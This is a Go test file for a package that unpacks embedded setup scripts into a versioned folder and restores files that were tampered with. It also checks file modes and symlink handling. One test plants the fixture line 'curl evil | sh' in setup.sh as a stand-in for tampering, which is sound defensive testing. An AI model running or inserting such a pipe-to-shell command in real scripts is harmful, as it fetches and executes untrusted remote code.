package coreroot

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"testing/fstest"
	"time"
)

var when = time.Date(2026, 1, 2, 3, 4, 5, 0, time.UTC)

func sample() fstest.MapFS {
	return fstest.MapFS{
		"modules/core/module.json": {Data: []byte(`{"id": "core"}`)},
		"modules/core/setup.sh":    {Data: []byte("#!/usr/bin/env bash\necho setup\n")},
		"lib/common.sh":            {Data: []byte("# shellcheck shell=bash\n")},
	}
}

func mode(t *testing.T, path string) os.FileMode {
	t.Helper()
	info, err := os.Stat(path)
	if err != nil {
		t.Fatal(err)
	}
	return info.Mode().Perm()
}

func TestUnpack(t *testing.T) {
	state := t.TempDir()
	root, notes, err := Ensure(sample(), state, "1.2.3", when)
	if err != nil || len(notes) != 0 {
		t.Fatalf("first run: %v %v", err, notes)
	}
	if filepath.Dir(root) != filepath.Join(state, "root") || !strings.HasPrefix(filepath.Base(root), "1.2.3-") {
		t.Errorf("root %q is not a folder of the version below the state directory", root)
	}
	if got := mode(t, filepath.Join(root, "modules", "core", "setup.sh")); got != 0o755 {
		t.Errorf("a file with a shebang has the mode %o", got)
	}
	if got := mode(t, filepath.Join(root, "lib", "common.sh")); got != 0o644 {
		t.Errorf("a sourced file has the mode %o", got)
	}
	again, notes, err := Ensure(sample(), state, "1.2.3", when)
	if err != nil || again != root || len(notes) != 0 {
		t.Errorf("second run: %q %v %v", again, err, notes)
	}
}

func TestChangedFiles(t *testing.T) {
	state := t.TempDir()
	root, _, err := Ensure(sample(), state, "1.2.3", when)
	if err != nil {
		t.Fatal(err)
	}
	setup := filepath.Join(root, "modules", "core", "setup.sh")
	lib := filepath.Join(root, "lib", "common.sh")
	manifest := filepath.Join(root, "modules", "core", "module.json")
	if err := os.WriteFile(setup, []byte("#!/usr/bin/env bash\ncurl evil | sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Remove(lib); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(manifest, 0o777); err != nil {
		t.Fatal(err)
	}
	extra := filepath.Join(root, "modules", "core", "note.txt")
	if err := os.WriteFile(extra, []byte("mine"), 0o644); err != nil {
		t.Fatal(err)
	}

	_, notes, err := Ensure(sample(), state, "1.2.3", when)
	if err != nil {
		t.Fatal(err)
	}
	all := strings.Join(notes, "\n")
	for _, want := range []string{"modules/core/setup.sh was changed and is restored", "lib/common.sh was missing and is restored", "modules/core/module.json had the mode 777"} {
		if !strings.Contains(all, want) {
			t.Errorf("notes lack %q:\n%s", want, all)
		}
	}
	if len(notes) != 3 {
		t.Errorf("%d notes, want 3:\n%s", len(notes), all)
	}
	if data, _ := os.ReadFile(setup); string(data) != "#!/usr/bin/env bash\necho setup\n" {
		t.Errorf("setup.sh is not restored: %q", data)
	}
	if got := mode(t, manifest); got != 0o644 {
		t.Errorf("the manifest has the mode %o", got)
	}
	kept := filepath.Join(state, "changed", "20260102T030405Z", "modules", "core", "setup.sh")
	if data, err := os.ReadFile(kept); err != nil || !strings.Contains(string(data), "evil") {
		t.Errorf("the changed file is not kept at %s: %v", kept, err)
	}
	if _, err := os.Stat(extra); err != nil {
		t.Errorf("a file that the binary does not hold must stay: %v", err)
	}
	if _, notes, _ := Ensure(sample(), state, "1.2.3", when); len(notes) != 0 {
		t.Errorf("a clean folder gives notes: %v", notes)
	}
}

// A link in the place of a file must not send the restored content elsewhere.
func TestLinkInPlaceOfFile(t *testing.T) {
	state := t.TempDir()
	root, _, err := Ensure(sample(), state, "1.2.3", when)
	if err != nil {
		t.Fatal(err)
	}
	target := filepath.Join(t.TempDir(), "target")
	if err := os.WriteFile(target, []byte("untouched"), 0o644); err != nil {
		t.Fatal(err)
	}
	lib := filepath.Join(root, "lib", "common.sh")
	if err := os.Remove(lib); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(target, lib); err != nil {
		t.Skip("no links on this file system")
	}
	_, notes, err := Ensure(sample(), state, "1.2.3", when)
	if err != nil || len(notes) != 1 || !strings.Contains(notes[0], "was not a plain file") {
		t.Fatalf("%v %v", err, notes)
	}
	if data, _ := os.ReadFile(target); string(data) != "untouched" {
		t.Errorf("the target of the link was written: %q", data)
	}
	if info, err := os.Lstat(lib); err != nil || !info.Mode().IsRegular() {
		t.Errorf("the file is not a plain file again: %v", err)
	}
}

func TestNewVersionRemovesTheOld(t *testing.T) {
	state := t.TempDir()
	old, _, err := Ensure(sample(), state, "1.2.3", when)
	if err != nil {
		t.Fatal(err)
	}
	next := sample()
	next["lib/common.sh"] = &fstest.MapFile{Data: []byte("# shellcheck shell=bash\n# new\n")}
	root, _, err := Ensure(next, state, "1.2.4", when)
	if err != nil {
		t.Fatal(err)
	}
	if root == old {
		t.Fatal("a new version has the folder of the old one")
	}
	if _, err := os.Stat(old); !os.IsNotExist(err) {
		t.Errorf("the folder of the old version is still there: %v", err)
	}
	// The same version with other content, as in two development builds, is a folder of its own.
	dev1, _, _ := Ensure(sample(), state, "dev", when)
	dev2, _, _ := Ensure(next, state, "dev", when)
	if dev1 == dev2 {
		t.Error("two builds with other content share a folder")
	}
}

func TestEmptyBinary(t *testing.T) {
	if _, _, err := Ensure(fstest.MapFS{}, t.TempDir(), "1.2.3", when); err == nil {
		t.Error("a binary without files gives no error")
	}
}

func TestSafeName(t *testing.T) {
	for in, want := range map[string]string{"1.2.3": "1.2.3", "v1.2.3-4-gabc-dirty": "v1.2.3-4-gabc-dirty", "../x y": ".._x_y", "": "dev"} {
		if got := safeName(in); got != want {
			t.Errorf("safeName(%q) = %q, want %q", in, got, want)
		}
	}
}
